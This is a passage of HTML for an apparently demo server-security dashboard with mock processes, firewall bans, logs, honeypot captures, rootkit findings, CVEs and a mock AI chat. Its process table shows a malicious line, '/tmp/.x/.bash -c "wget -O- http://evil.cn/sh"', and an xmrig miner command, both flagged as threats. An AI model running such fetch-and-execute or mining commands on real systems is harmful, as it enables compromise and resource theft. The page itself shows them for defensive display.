        <div class="stat-card danger"><div class="stat-value" style="color:var(--danger)">2</div><div class="stat-label">Suspicious</div></div>
      </div>
      <div class="card">
        <div class="card-header"><span class="card-title">🏃 Top Processes</span></div>
        <div class="input-row"><input placeholder="🔍 Search by PID, name, user..."></div>
        <table><thead><tr><th>PID</th><th>User</th><th>Process</th><th>CPU%</th><th>MEM%</th><th>Started</th><th>Risk</th><th>Action</th></tr></thead><tbody>
          <tr><td class="mono">23451</td><td>nobody</td><td class="mono">xmrig --donate-level=1 -o pool.minexmr.com</td><td><span style="color:var(--danger)">87.2%</span></td><td>12.4%</td><td>5m ago</td><td><span class="tag danger">CRITICAL</span></td><td><button class="btn btn-danger" style="padding:4px 10px">Kill</button></td></tr>
          <tr><td class="mono">12847</td><td>www-data</td><td class="mono">/usr/sbin/php-fpm8.1: pool www</td><td>3.2%</td><td>4.8%</td><td>2h ago</td><td><span class="tag success">OK</span></td><td>—</td></tr>
          <tr><td class="mono">894</td><td>mysql</td><td class="mono">/usr/sbin/mysqld --daemonize</td><td>4.1%</td><td><span style="color:var(--warning)">18.7%</span></td><td>3d ago</td><td><span class="tag success">OK</span></td><td>—</td></tr>
          <tr><td class="mono">500937</td><td>root</td><td class="mono">node src/api/server.js</td><td>2.4%</td><td>6.2%</td><td>1d ago</td><td><span class="tag success">OK</span></td><td>—</td></tr>
          <tr><td class="mono">31204</td><td>root</td><td class="mono">/tmp/.x/.bash -c "wget -O- http://evil.cn/sh"</td><td>0.1%</td><td>0.2%</td><td>15m ago</td><td><span class="tag danger">MALWARE</span></td><td><button class="btn btn-danger" style="padding:4px 10px">Kill</button></td></tr>
          <tr><td class="mono">1245</td><td>root</td><td class="mono">/usr/sbin/sshd -D</td><td>0.0%</td><td>0.4%</td><td>5d ago</td><td><span class="tag success">OK</span></td><td>—</td></tr>
          <tr><td class="mono">3557452</td><td>root</td><td class="mono">node landing-server.js</td><td>0.3%</td><td>1.2%</td><td>1h ago</td><td><span class="tag success">OK</span></td><td>—</td></tr>
        </tbody></table>
      </div>
    </div>

    <!-- ===================== FIREWALL ===================== -->
    <div class="page" data-page="firewall">
      <div class="page-header"><h2 class="page-title">🔥 Firewall (UFW + iptables)</h2><div><button class="btn">📋 Rules</button> <button class="btn btn-primary">➕ Add Rule</button></div></div>
      <div class="stats">
        <div class="stat-card success"><div class="stat-value" style="color:var(--success)">ACTIVE</div><div class="stat-label">UFW Status</div></div>
        <div class="stat-card"><div class="stat-value">42</div><div class="stat-label">Active Rules</div></div>
        <div class="stat-card warning"><div class="stat-value" style="color:var(--warning)">147</div><div class="stat-label">Banned IPs</div></div>
        <div class="stat-card danger"><div class="stat-value" style="color:var(--danger)">8,234</div><div class="stat-label">Drops (24h)</div></div>
      </div>
      <div class="card">
        <div class="card-header"><span class="card-title">🚫 Blocked IPs</span><a class="card-action">Unban All Expired →</a></div>
        <div class="input-row"><input placeholder="🔍 IP / CIDR..."><button class="btn btn-danger">🔨 Block IP</button></div>
        <table><thead><tr><th>IP</th><th>Country</th><th>Reason</th><th>Attempts</th><th>Banned</th><th>Expires</th><th>Status</th><th>Action</th></tr></thead><tbody>
          <tr><td class="mono">185.220.101.42</td><td>🇩🇪 DE</td><td>SSH Brute Force</td><td>234</td><td>2m ago</td><td>permanent</td><td><span class="tag danger">BANNED</span></td><td><a class="card-action">Unban</a></td></tr>
          <tr><td class="mono">45.155.91.18</td><td>🇷🇺 RU</td><td>Port Scan</td><td>1,247</td><td>12m ago</td><td>24h</td><td><span class="tag danger">BANNED</span></td><td><a class="card-action">Unban</a></td></tr>
          <tr><td class="mono">192.241.220.44</td><td>🇺🇸 US</td><td>SQL Injection</td><td>17</td><td>31m ago</td><td>7d</td><td><span class="tag danger">BANNED</span></td><td><a class="card-action">Unban</a></td></tr>
          <tr><td class="mono">103.45.78.122</td><td>🇨🇳 CN</td><td>HTTP Flood</td><td>5,891</td><td>1h ago</td><td>1h</td><td><span class="tag warning">RATE-LIMIT</span></td><td><a class="card-action">Unban</a></td></tr>
          <tr><td class="mono">194.165.16.77</td><td>🇳🇱 NL</td><td>Vuln Probe</td><td>89</td><td>2h ago</td><td>permanent</td><td><span class="tag danger">BANNED</span></td><td><a class="card-action">Unban</a></td></tr>
          <tr><td class="mono">5.188.10.156</td><td>🇷🇴 RO</td><td>WordPress Brute</td><td>412</td><td>3h ago</td><td>permanent</td><td><span class="tag danger">BANNED</span></td><td><a class="card-action">Unban</a></td></tr>
        </tbody></table>
      </div>
      <div class="card">
        <div class="card-header"><span class="card-title">📜 UFW Rules</span></div>
        <div style="background:var(--bg-input);padding:14px;border-radius:6px;font-family:monospace;font-size:12px;line-height:1.8">
<span style="color:var(--success)">22/tcp</span>     ALLOW IN    Anywhere   <span style="color:var(--text-dim)"># SSH (rate-limited)</span><br>
<span style="color:var(--success)">80/tcp</span>     ALLOW IN    Anywhere   <span style="color:var(--text-dim)"># HTTP</span><br>
<span style="color:var(--success)">443/tcp</span>    ALLOW IN    Anywhere   <span style="color:var(--text-dim)"># HTTPS</span><br>
<span style="color:var(--success)">7777/tcp</span>   ALLOW IN    Anywhere   <span style="color:var(--text-dim)"># Landing</span><br>
<span style="color:var(--danger)">3306/tcp</span>   DENY IN     Anywhere   <span style="color:var(--text-dim)"># MySQL (LAN only)</span><br>
<span style="color:var(--danger)">6379/tcp</span>   DENY IN     Anywhere   <span style="color:var(--text-dim)"># Redis (LAN only)</span><br>
<span style="color:var(--warning)">CN/RU/KP</span>   DENY IN     Anywhere   <span style="color:var(--text-dim)"># Geo-block</span>
        </div>
      </div>
    </div>

    <!-- ===================== LOGS ===================== -->
    <div class="page" data-page="logs">
      <div class="page-header"><h2 class="page-title">📜 System Logs <span class="live"><span class="live-dot"></span>STREAMING</span></h2><div><button class="btn">⏸️ Pause</button> <button class="btn">📥 Export</button></div></div>
      <div class="card">
        <div class="card-header"><span class="card-title">🔴 Live Log Stream</span></div>
        <div class="input-row"><input placeholder="🔍 grep..."><select><option>All Sources</option><option>auth.log</option><option>syslog</option><option>nginx</option><option>kern.log</option></select><select><option>All Levels</option><option>ERROR</option><option>WARN</option><option>INFO</option></select></div>
        <div id="log-stream" style="background:var(--bg-input);border-radius:6px;max-height:520px;overflow-y:auto">
          <div class="log-line"><span class="log-time">2026-05-01 22:49:12</span><span class="log-level err">ERROR</span><span>auth.log: Failed password for root from 185.220.101.42 port 38422 ssh2</span></div>
          <div class="log-line"><span class="log-time">2026-05-01 22:49:08</span><span class="log-level warn">WARN</span><span>fail2ban: [sshd] Ban 185.220.101.42 (234 attempts)</span></div>
          <div class="log-line"><span class="log-time">2026-05-01 22:48:55</span><span class="log-level ok">OK</span><span>anti-hacker: AI analysis complete — confidence 0.97 (CRITICAL)</span></div>
          <div class="log-line"><span class="log-time">2026-05-01 22:48:32</span><span class="log-level err">ERROR</span><span>kern.log: iptables-DROP IN=eth0 SRC=45.155.91.18 DPT=22</span></div>
          <div class="log-line"><span class="log-time">2026-05-01 22:48:15</span><span class="log-level warn">WARN</span><span>nginx: limiting requests, excess: 50.234 by zone "api" client: 103.45.78.122</span></div>
          <div class="log-line"><span class="log-time">2026-05-01 22:47:58</span><span class="log-level info">INFO</span><span>anti-hacker: Honeypot SSH triggered — captured creds root:admin123</span></div>
          <div class="log-line"><span class="log-time">2026-05-01 22:47:42</span><span class="log-level err">ERROR</span><span>auth.log: Failed password for admin from 192.241.220.44 port 51234</span></div>
          <div class="log-line"><span class="log-time">2026-05-01 22:47:21</span><span class="log-level warn">WARN</span><span>FIM: /etc/passwd modified — hash mismatch</span></div>
          <div class="log-line"><span class="log-time">2026-05-01 22:47:05</span><span class="log-level ok">OK</span><span>telegram: Alert sent to chat 12345 (msg_id 8234)</span></div>
          <div class="log-line"><span class="log-time">2026-05-01 22:46:48</span><span class="log-level info">INFO</span><span>anti-hacker: Patrol cycle complete — 187 procs, 65 conns, 0 anomalies</span></div>
          <div class="log-line"><span class="log-time">2026-05-01 22:46:22</span><span class="log-level err">ERROR</span><span>nginx: 403 Forbidden — /admin/.env from 5.188.10.156</span></div>
          <div class="log-line"><span class="log-time">2026-05-01 22:45:55</span><span class="log-level warn">WARN</span><span>rootkit-scan: suspicious file /tmp/.x/.bash (executable, hidden)</span></div>
        </div>
      </div>
    </div>

    <!-- ===================== HONEYPOT ===================== -->
    <div class="page" data-page="honeypot">
      <div class="page-header"><h2 class="page-title">🍯 Honeypot</h2><div><button class="btn">⚙️ Configure</button></div></div>
      <div class="stats">
        <div class="stat-card success"><div class="stat-value" style="color:var(--success)">6</div><div class="stat-label">Active Traps</div></div>
        <div class="stat-card warning"><div class="stat-value" style="color:var(--warning)">58</div><div class="stat-label">Captures Today</div></div>
        <div class="stat-card danger"><div class="stat-value" style="color:var(--danger)">12</div><div class="stat-label">Unique Attackers</div></div>
        <div class="stat-card purple"><div class="stat-value" style="color:var(--purple)">87</div><div class="stat-label">Credentials Stolen</div></div>
      </div>
      <div class="card">
        <div class="card-header"><span class="card-title">🪤 Active Honeypot Services</span></div>
        <div class="feature-grid">
          <div class="feature-row"><span class="feature-name"><span class="dot green"></span>🔐 SSH (port 2222)</span><span class="tag success">23 hits</span></div>
          <div class="feature-row"><span class="feature-name"><span class="dot green"></span>🐬 MySQL (port 3307)</span><span class="tag success">8 hits</span></div>
          <div class="feature-row"><span class="feature-name"><span class="dot green"></span>🌐 HTTP (port 8080)</span><span class="tag success">15 hits</span></div>
          <div class="feature-row"><span class="feature-name"><span class="dot green"></span>📦 Redis (port 6380)</span><span class="tag success">5 hits</span></div>
          <div class="feature-row"><span class="feature-name"><span class="dot green"></span>📁 FTP (port 2121)</span><span class="tag success">4 hits</span></div>
          <div class="feature-row"><span class="feature-name"><span class="dot green"></span>📞 Telnet (port 2323)</span><span class="tag success">3 hits</span></div>
        </div>
      </div>
      <div class="card">
        <div class="card-header"><span class="card-title">🎣 Recent Captures</span></div>
        <table><thead><tr><th>Time</th><th>Service</th><th>IP</th><th>Country</th><th>Username</th><th>Password</th><th>Action</th></tr></thead><tbody>
          <tr><td>2m ago</td><td>SSH</td><td class="mono">185.220.101.42</td><td>🇩🇪 DE</td><td class="mono">root</td><td class="mono">admin123</td><td><span class="tag danger">BANNED</span></td></tr>
          <tr><td>5m ago</td><td>SSH</td><td class="mono">45.155.91.18</td><td>🇷🇺 RU</td><td class="mono">admin</td><td class="mono">P@ssw0rd</td><td><span class="tag danger">BANNED</span></td></tr>
          <tr><td>12m ago</td><td>MySQL</td><td class="mono">103.45.78.122</td><td>🇨🇳 CN</td><td class="mono">root</td><td class="mono">123456</td><td><span class="tag danger">BANNED</span></td></tr>
          <tr><td>23m ago</td><td>Redis</td><td class="mono">194.165.16.77</td><td>🇳🇱 NL</td><td>—</td><td>(no auth)</td><td><span class="tag danger">BANNED</span></td></tr>
          <tr><td>34m ago</td><td>HTTP</td><td class="mono">5.188.10.156</td><td>🇷🇴 RO</td><td class="mono">admin</td><td class="mono">wordpress</td><td><span class="tag danger">BANNED</span></td></tr>
          <tr><td>1h ago</td><td>FTP</td><td class="mono">222.187.232.205</td><td>🇨🇳 CN</td><td class="mono">anonymous</td><td class="mono">user@</td><td><span class="tag danger">BANNED</span></td></tr>
        </tbody></table>
      </div>
    </div>

    <!-- ===================== ROOTKIT ===================== -->
    <div class="page" data-page="rootkit">
      <div class="page-header"><h2 class="page-title">🔬 Rootkit Scanner</h2><div><button class="btn btn-primary">🔍 Run Deep Scan</button></div></div>
      <div class="stats">
        <div class="stat-card success"><div class="stat-value" style="color:var(--success)">847</div><div class="stat-label">Files Scanned</div></div>
        <div class="stat-card danger"><div class="stat-value" style="color:var(--danger)">2</div><div class="stat-label">Suspicious Found</div></div>
        <div class="stat-card warning"><div class="stat-value" style="color:var(--warning)">5</div><div class="stat-label">Hidden Processes</div></div>
        <div class="stat-card"><div class="stat-value">23m</div><div class="stat-label">Last Scan</div></div>
      </div>
      <div class="card">
        <div class="card-header"><span class="card-title">⚠️ Detection Results</span></div>
        <div class="threat-list">
          <div class="threat-item"><span class="threat-icon">🔴</span><div class="threat-body"><div class="threat-title">Hidden Executable: /tmp/.x/.bash</div><div class="threat-meta">Permission 4755 (setuid root) · Hidden directory · MD5: a3f2e8...</div></div></div>
          <div class="threat-item"><span class="threat-icon">🔴</span><div class="threat-body"><div class="threat-title">Suspicious Kernel Module: hide_proc.ko</div><div class="threat-meta">Not in /lib/modules · Loaded via insmod · Hides PIDs 31204, 31205</div></div></div>
          <div class="threat-item warn"><span class="threat-icon">⚠️</span><div class="threat-body"><div class="threat-title">PID Hidden from /proc</div><div class="threat-meta">PID 31204 · 31205 · 31206 · 31207 · 31208 — visible via syscall but not /proc</div></div></div>
          <div class="threat-item warn"><span class="threat-icon">⚠️</span><div class="threat-body"><div class="threat-title">Modified System Binary</div><div class="threat-meta">/usr/bin/ps — md5 mismatch with package db (suspected ps trojan)</div></div></div>
          <div class="threat-item ok"><span class="threat-icon">✅</span><div class="threat-body"><div class="threat-title">/etc/sudoers — clean</div><div class="threat-meta">No NOPASSWD additions · No backdoor users</div></div></div>
          <div class="threat-item ok"><span class="threat-icon">✅</span><div class="threat-body"><div class="threat-title">~/.ssh/authorized_keys — clean</div><div class="threat-meta">2 expected keys · No new entries</div></div></div>
        </div>
      </div>
      <div class="card">
        <div class="card-header"><span class="card-title">📊 Scan Coverage</span></div>
        <div style="display:grid;gap:12px">
          <div><div style="display:flex;justify-content:space-between;font-size:13px;margin-bottom:4px"><span>chkrootkit signatures</span><span>67/67 ✓</span></div><div class="progress"><div class="progress-bar success" style="width:100%"></div></div></div>
          <div><div style="display:flex;justify-content:space-between;font-size:13px;margin-bottom:4px"><span>rkhunter checks</span><span>521/521 ✓</span></div><div class="progress"><div class="progress-bar success" style="width:100%"></div></div></div>
          <div><div style="display:flex;justify-content:space-between;font-size:13px;margin-bottom:4px"><span>Custom IOC database</span><span>1,847 hashes</span></div><div class="progress"><div class="progress-bar" style="width:100%"></div></div></div>
          <div><div style="display:flex;justify-content:space-between;font-size:13px;margin-bottom:4px"><span>Kernel module integrity</span><span>142/142</span></div><div class="progress"><div class="progress-bar success" style="width:100%"></div></div></div>
        </div>
      </div>
    </div>

    <!-- ===================== CONTAINERS ===================== -->
    <div class="page" data-page="containers">
      <div class="page-header"><h2 class="page-title">🐳 Container Security</h2><div><button class="btn">🔄 Refresh</button> <button class="btn btn-primary">🛡️ Scan All</button></div></div>
      <div class="stats">
        <div class="stat-card success"><div class="stat-value" style="color:var(--success)">8</div><div class="stat-label">Running</div></div>
        <div class="stat-card warning"><div class="stat-value" style="color:var(--warning)">3</div><div class="stat-label">Vulnerable Images</div></div>
        <div class="stat-card danger"><div class="stat-value" style="color:var(--danger)">1</div><div class="stat-label">Privileged</div></div>
        <div class="stat-card"><div class="stat-value">142</div><div class="stat-label">Total Layers</div></div>
      </div>
      <div class="card">
        <div class="card-header"><span class="card-title">📦 Running Containers</span></div>
        <table><thead><tr><th>Container</th><th>Image</th><th>Status</th><th>Ports</th><th>Vulns</th><th>Privileged</th><th>Risk</th></tr></thead><tbody>
          <tr><td class="mono">webapp-prod</td><td>nginx:1.25-alpine</td><td><span class="tag success">RUNNING</span></td><td>80,443</td><td>0</td><td>No</td><td><span class="tag success">LOW</span></td></tr>
          <tr><td class="mono">postgres-db</td><td>postgres:15.4</td><td><span class="tag success">RUNNING</span></td><td>5432</td><td>2 medium</td><td>No</td><td><span class="tag warning">MED</span></td></tr>
          <tr><td class="mono">legacy-app</td><td>node:14-alpine</td><td><span class="tag success">RUNNING</span></td><td>3000</td><td>14 (3 high)</td><td>No</td><td><span class="tag danger">HIGH</span></td></tr>
          <tr><td class="mono">redis-cache</td><td>redis:7.2</td><td><span class="tag success">RUNNING</span></td><td>6379</td><td>0</td><td>No</td><td><span class="tag success">LOW</span></td></tr>
          <tr><td class="mono">monitoring</td><td>grafana:10.2</td><td><span class="tag success">RUNNING</span></td><td>3000</td><td>1 low</td><td>No</td><td><span class="tag success">LOW</span></td></tr>
          <tr><td class="mono">debug-tool</td><td>ubuntu:22.04</td><td><span class="tag success">RUNNING</span></td><td>—</td><td>5</td><td><span class="tag danger">YES</span></td><td><span class="tag danger">CRITICAL</span></td></tr>
          <tr><td class="mono">backup-job</td><td>alpine:3.19</td><td><span class="tag warning">EXITED</span></td><td>—</td><td>0</td><td>No</td><td><span class="tag success">LOW</span></td></tr>
        </tbody></table>
      </div>
    </div>

    <!-- ===================== AI PREDICTOR ===================== -->
    <div class="page" data-page="ai">
      <div class="page-header"><h2 class="page-title">🔮 AI Attack Predictor <span class="tag purple">GPT-4o</span></h2><div><button class="btn">🔄 Re-train</button> <button class="btn btn-primary">💬 Ask AI</button></div></div>
      <div class="stats">
        <div class="stat-card purple"><div class="stat-value" style="color:var(--purple)">312</div><div class="stat-label">Analyses (24h)</div></div>
        <div class="stat-card success"><div class="stat-value" style="color:var(--success)">99.2%</div><div class="stat-label">Accuracy</div></div>
        <div class="stat-card"><div class="stat-value">47ms</div><div class="stat-label">Avg Latency</div></div>
        <div class="stat-card warning"><div class="stat-value" style="color:var(--warning)">$2.34</div><div class="stat-label">Today's Cost</div></div>
      </div>
      <div class="card" style="border-left:4px solid var(--purple)">
        <div class="card-header"><span class="card-title">🎯 Next-24h Threat Forecast</span></div>
        <div class="threat-list">
          <div class="threat-item"><span class="threat-icon">🔮</span><div class="threat-body"><div class="threat-title">SSH Brute Force surge expected (probability 87%)</div><div class="threat-meta">Pattern: Russian botnet active · Recommend: enable strict rate-limit on port 22</div></div></div>
          <div class="threat-item warn"><span class="threat-icon">🔮</span><div class="threat-body"><div class="threat-title">WordPress xmlrpc.php attack likely (probability 72%)</div><div class="threat-meta">Based on 5 similar IPs scanning /wp-* in last 6h · Recommend: block xmlrpc</div></div></div>
          <div class="threat-item info"><span class="threat-icon">🔮</span><div class="threat-body"><div class="threat-title">Cryptominer recurrence (probability 64%)</div><div class="threat-meta">xmrig signature detected previously · Monitor /tmp, /var/tmp, /dev/shm</div></div></div>
          <div class="threat-item info"><span class="threat-icon">🔮</span><div class="threat-body"><div class="threat-title">DDoS via UDP amplification (probability 41%)</div><div class="threat-meta">Increased DNS query patterns from suspicious sources</div></div></div>
        </div>
      </div>
      <div class="card">
        <div class="card-header"><span class="card-title">💬 AI Chat — ถาม AI เรื่อง security</span></div>
        <div style="background:var(--bg-input);padding:14px;border-radius:8px;margin-bottom:12px">
          <div style="font-size:12px;color:var(--text-dim);margin-bottom:6px"><b>👤 You:</b></div>
          <div style="font-size:13px;margin-bottom:14px">PID 23451 ทำอะไรน่าสงสัย? ควร kill ไหม?</div>
          <div style="font-size:12px;color:var(--purple);margin-bottom:6px"><b>🤖 GPT-4o:</b></div>
          <div style="font-size:13px;line-height:1.6">PID 23451 เป็น <code>xmrig</code> — Monero cryptominer ที่กำลังขุด crypto โดยใช้ CPU 87%. มันรันด้วย user <code>nobody</code> และ connect ไปยัง <code>pool.minexmr.com</code>. <b>แนะนำให้ kill ทันที</b> และตรวจหาทางที่ malware เข้ามาได้ — น่าจะมาจาก SSH brute force ที่ผ่านมา หรือ vulnerable web app. ผมจะสั่ง:<br><br><code style="background:var(--bg-card);padding:8px;display:block;border-radius:4px">kill -9 23451 && find / -name "xmrig*" -delete && fail2ban-client set sshd banip 185.220.101.42</code></div>
        </div>
        <div class="input-row"><input placeholder="ถามอะไรก็ได้... เช่น 'IP 45.155.91.18 อันตรายไหม?'"><button class="btn btn-primary">💬 Send</button></div>
      </div>
    </div>

    <!-- ===================== DECEPTION ===================== -->
    <div class="page" data-page="deception">
      <div class="page-header"><h2 class="page-title">🎭 Deception Engine</h2><div><button class="btn">⚙️ Configure</button></div></div>
      <div class="stats">
        <div class="stat-card success"><div class="stat-value" style="color:var(--success)">24</div><div class="stat-label">Active Decoys</div></div>
        <div class="stat-card warning"><div class="stat-value" style="color:var(--warning)">31</div><div class="stat-label">Decoys Triggered</div></div>
        <div class="stat-card danger"><div class="stat-value" style="color:var(--danger)">9</div><div class="stat-label">Attackers Caught</div></div>
        <div class="stat-card purple"><div class="stat-value" style="color:var(--purple)">156</div><div class="stat-label">Fake Files Read</div></div>
      </div>
      <div class="card">
        <div class="card-header"><span class="card-title">🪤 Deployed Decoys</span></div>
        <table><thead><tr><th>Type</th><th>Location</th><th>Triggers</th><th>Last Hit</th><th>Status</th></tr></thead><tbody>
          <tr><td>📄 Fake .env</td><td class="mono">/var/www/html/.env.bak</td><td>14</td><td>5m ago</td><td><span class="tag warning">TRIGGERED</span></td></tr>
          <tr><td>🔑 Fake SSH key</td><td class="mono">/home/admin/.ssh/id_rsa.bak</td><td>8</td><td>23m ago</td><td><span class="tag warning">TRIGGERED</span></td></tr>
          <tr><td>💾 Fake DB dump</td><td class="mono">/backup/users_2024.sql</td><td>3</td><td>1h ago</td><td><span class="tag warning">TRIGGERED</span></td></tr>
          <tr><td>👤 Honey user</td><td class="mono">/etc/passwd: dbadmin</td><td>5</td><td>2h ago</td><td><span class="tag warning">TRIGGERED</span></td></tr>
          <tr><td>📦 Fake API key</td><td class="mono">/srv/app/config.json</td><td>1</td><td>3h ago</td><td><span class="tag warning">TRIGGERED</span></td></tr>
          <tr><td>🌐 Fake admin panel</td><td class="mono">/admin-panel-old/</td><td>0</td><td>—</td><td><span class="tag success">ACTIVE</span></td></tr>
        </tbody></table>
      </div>
    </div>

    <!-- ===================== VULN SCANNER ===================== -->
    <div class="page" data-page="vuln">
      <div class="page-header"><h2 class="page-title">🔍 Vulnerability Scanner</h2><div><button class="btn btn-primary">🔍 Scan Now</button></div></div>
      <div class="stats">
        <div class="stat-card danger"><div class="stat-value" style="color:var(--danger)">3</div><div class="stat-label">Critical (CVSS 9+)</div></div>
        <div class="stat-card warning"><div class="stat-value" style="color:var(--warning)">12</div><div class="stat-label">High (CVSS 7-9)</div></div>
        <div class="stat-card"><div class="stat-value">28</div><div class="stat-label">Medium</div></div>
        <div class="stat-card success"><div class="stat-value" style="color:var(--success)">95.4%</div><div class="stat-label">Patched</div></div>
      </div>
      <div class="card">
        <div class="card-header"><span class="card-title">🐛 Detected CVEs</span></div>
        <table><thead><tr><th>CVE ID</th><th>Package</th><th>Installed</th><th>Fixed In</th><th>CVSS</th><th>Action</th></tr></thead><tbody>
          <tr><td class="mono">CVE-2024-3094</td><td>xz-utils</td><td>5.4.0</td><td>5.4.6</td><td><span class="tag danger">10.0</span></td><td><button class="btn btn-success" style="padding:4px 10px">apt upgrade</button></td></tr>
          <tr><td class="mono">CVE-2024-6387</td><td>openssh-server</td><td>9.2p1</td><td>9.8p1</td><td><span class="tag danger">9.8</span></td><td><button class="btn btn-success" style="padding:4px 10px">apt upgrade</button></td></tr>
          <tr><td class="mono">CVE-2024-1086</td><td>linux-image</td><td>6.1.0-13</td><td>6.1.0-18</td><td><span class="tag danger">9.0</span></td><td><button class="btn btn-success" style="padding:4px 10px">apt upgrade</button></td></tr>
          <tr><td class="mono">CVE-2024-2961</td><td>libc6</td><td>2.36-9</td><td>2.36-9+u1</td><td><span class="tag warning">8.1</span></td><td><button class="btn btn-success" style="padding:4px 10px">apt upgrade</button></td></tr>
          <tr><td class="mono">CVE-2023-50387</td><td>bind9</td><td>9.18.19</td><td>9.18.24</td><td><span class="tag warning">7.5</span></td><td><button class="btn btn-success" style="padding:4px 10px">apt upgrade</button></td></tr>
          <tr><td class="mono">CVE-2024-0985</td><td>postgresql-15</td><td>15.4</td><td>15.6</td><td><span class="tag warning">7.2</span></td><td><button class="btn btn-success" style="padding:4px 10px">apt upgrade</button></td></tr>
        </tbody></table>
      </div>
    </div>

    <!-- ===================== COMPLIANCE ===================== -->
    <div class="page" data-page="compliance">
      <div class="page-header"><h2 class="page-title">📋 Compliance</h2><div><button class="btn btn-primary">📄 Generate Report</button></div></div>
      <div class="stats">
        <div class="stat-card success"><div class="stat-value" style="color:var(--success)">5</div><div class="stat-label">Standards</div></div>
        <div class="stat-card"><div class="stat-value">87%</div><div class="stat-label">Avg Compliance</div></div>
        <div class="stat-card warning"><div class="stat-value" style="color:var(--warning)">23</div><div class="stat-label">Open Findings</div></div>
        <div class="stat-card success"><div class="stat-value" style="color:var(--success)">142</div><div class="stat-label">Controls Passed</div></div>
      </div>
      <div class="card">
        <div class="card-header"><span class="card-title">📊 Compliance Status</span></div>
        <div style="display:grid;gap:16px">
          <div><div style="display:flex;justify-content:space-between;font-size:14px;margin-bottom:6px"><span><b>💳 PCI-DSS v4.0</b> — Payment Card Industry</span><span><span class="tag success">94%</span></span></div><div class="progress"><div class="progress-bar success" style="width:94%"></div></div></div>
          <div><div style="display:flex;justify-content:space-between;font-size:14px;margin-bottom:6px"><span><b>🏥 HIPAA</b> — Health Insurance Privacy</span><span><span class="tag success">91%</span></span></div><div class="progress"><div class="progress-bar success" style="width:91%"></div></div></div>
          <div><div style="display:flex;justify-content:space-between;font-size:14px;margin-bottom:6px"><span><b>🛡️ ISO 27001</b> — Information Security</span><span><span class="tag" style="background:rgba(210,153,34,.15);color:var(--warning)">85%</span></span></div><div class="progress"><div class="progress-bar" style="width:85%"></div></div></div>
          <div><div style="display:flex;justify-content:space-between;font-size:14px;margin-bottom:6px"><span><b>🔒 SOC 2 Type II</b></span><span><span class="tag" style="background:rgba(210,153,34,.15);color:var(--warning)">82%</span></span></div><div class="progress"><div class="progress-bar" style="width:82%"></div></div></div>
          <div><div style="display:flex;justify-content:space-between;font-size:14px;margin-bottom:6px"><span><b>🇪🇺 GDPR</b> — EU Data Protection</span><span><span class="tag" style="background:rgba(210,153,34,.15);color:var(--warning)">79%</span></span></div><div class="progress"><div class="progress-bar danger" style="width:79%"></div></div></div>
        </div>
      </div>
      <div class="card">
        <div class="card-header"><span class="card-title">📑 Recent Reports</span></div>
        <table><thead><tr><th>Standard</th><th>Generated</th><th>Score</th><th>Findings</th><th>Action</th></tr></thead><tbody>
          <tr><td>PCI-DSS</td><td>2 hours ago</td><td><span class="tag success">94%</span></td><td>4 minor</td><td><a class="card-action">📄 Download HTML</a></td></tr>
          <tr><td>HIPAA</td><td>1 day ago</td><td><span class="tag success">91%</span></td><td>6 minor</td><td><a class="card-action">📄 Download HTML</a></td></tr>
          <tr><td>ISO 27001</td><td>3 days ago</td><td><span class="tag warning">85%</span></td><td>12 medium</td><td><a class="card-action">📄 Download HTML</a></td></tr>
          <tr><td>SOC 2</td><td>1 week ago</td><td><span class="tag warning">82%</span></td><td>15 medium</td><td><a class="card-action">📄 Download HTML</a></td></tr>
          <tr><td>GDPR</td><td>2 weeks ago</td><td><span class="tag warning">79%</span></td><td>8 high</td><td><a class="card-action">📄 Download HTML</a></td></tr>
        </tbody></table>
      </div>
    </div>

    <!-- ===================== SETTINGS ===================== -->
    <div class="page" data-page="settings">
      <div class="page-header"><h2 class="page-title">⚙️ Settings</h2><div><button class="btn btn-success">💾 Save Changes</button></div></div>
      <div class="card">
        <div class="card-header"><span class="card-title">🔑 API Keys</span></div>
        <p style="color:var(--warning);font-size:13px;margin-bottom:16px">⚠️ <b>Demo only</b> — ใน production จริง คุณต้องใส่ key ของคุณเองที่ <code>.env</code></p>
        <div style="display:grid;gap:12px">
          <div class="feature-row"><span class="feature-name">🤖 OpenAI (GPT-4o)</span><span class="mono" style="color:var(--text-dim)">sk-•••••••••••••••5xZ</span></div>
          <div class="feature-row"><span class="feature-name">🧠 Anthropic (Claude)</span><span class="mono" style="color:var(--text-dim)">— (not configured)</span></div>
          <div class="feature-row"><span class="feature-name">🦙 Ollama</span><span class="mono" style="color:var(--success)">http://localhost:11434</span></div>
          <div class="feature-row"><span class="feature-name">📱 Telegram Bot</span><span class="mono" style="color:var(--text-dim)">123456789:•••••••wXyZ</span></div>
          <div class="feature-row"><span class="feature-name">🌍 VirusTotal</span><span class="mono" style="color:var(--text-dim)">vt_•••••••••••a4f</span></div>
          <div class="feature-row"><span class="feature-name">🛰️ AbuseIPDB</span><span class="mono" style="color:var(--text-dim)">— (not configured)</span></div>
        </div>
      </div>
      <div class="card">
        <div class="card-header"><span class="card-title">⚙️ Modules</span></div>
        <div class="feature-grid">
          <div class="feature-row"><span class="feature-name">🔥 Firewall (UFW)</span><span class="toggle"></span></div>
          <div class="feature-row"><span class="feature-name">🛡️ Fail2Ban</span><span class="toggle"></span></div>
          <div class="feature-row"><span class="feature-name">🍯 Honeypot</span><span class="toggle"></span></div>
          <div class="feature-row"><span class="feature-name">🔬 Rootkit Scanner</span><span class="toggle"></span></div>
          <div class="feature-row"><span class="feature-name">🤖 AI Analysis</span><span class="toggle"></span></div>
          <div class="feature-row"><span class="feature-name">📱 Telegram Alerts</span><span class="toggle"></span></div>
          <div class="feature-row"><span class="feature-name">🐳 Container Security</span><span class="toggle"></span></div>
          <div class="feature-row"><span class="feature-name">🌍 Geo-Block</span><span class="toggle"></span></div>
          <div class="feature-row"><span class="feature-name">📋 Compliance Reports</span><span class="toggle off"></span></div>
          <div class="feature-row"><span class="feature-name">🔮 AI Predictor</span><span class="toggle"></span></div>
          <div class="feature-row"><span class="feature-name">🎭 Deception Engine</span><span class="toggle"></span></div>
          <div class="feature-row"><span class="feature-name">🔍 Vuln Scanner</span><span class="toggle"></span></div>
        </div>
      </div>
      <div class="card">
        <div class="card-header"><span class="card-title">🖥️ System Info</span></div>
        <table><tbody>
          <tr><td><b>App Version</b></td><td class="mono">anti-hacker v5.3.0</td></tr>
          <tr><td><b>Node.js</b></td><td class="mono">v20.20.0</td></tr>
          <tr><td><b>OS</b></td><td class="mono">Linux 6.1.0-13-amd64 (Debian 12)</td></tr>
          <tr><td><b>Uptime</b></td><td class="mono">14 days, 7 hours</td></tr>
          <tr><td><b>License</b></td><td><span class="tag success">MIT</span></td></tr>
        </tbody></table>
      </div>
    </div>

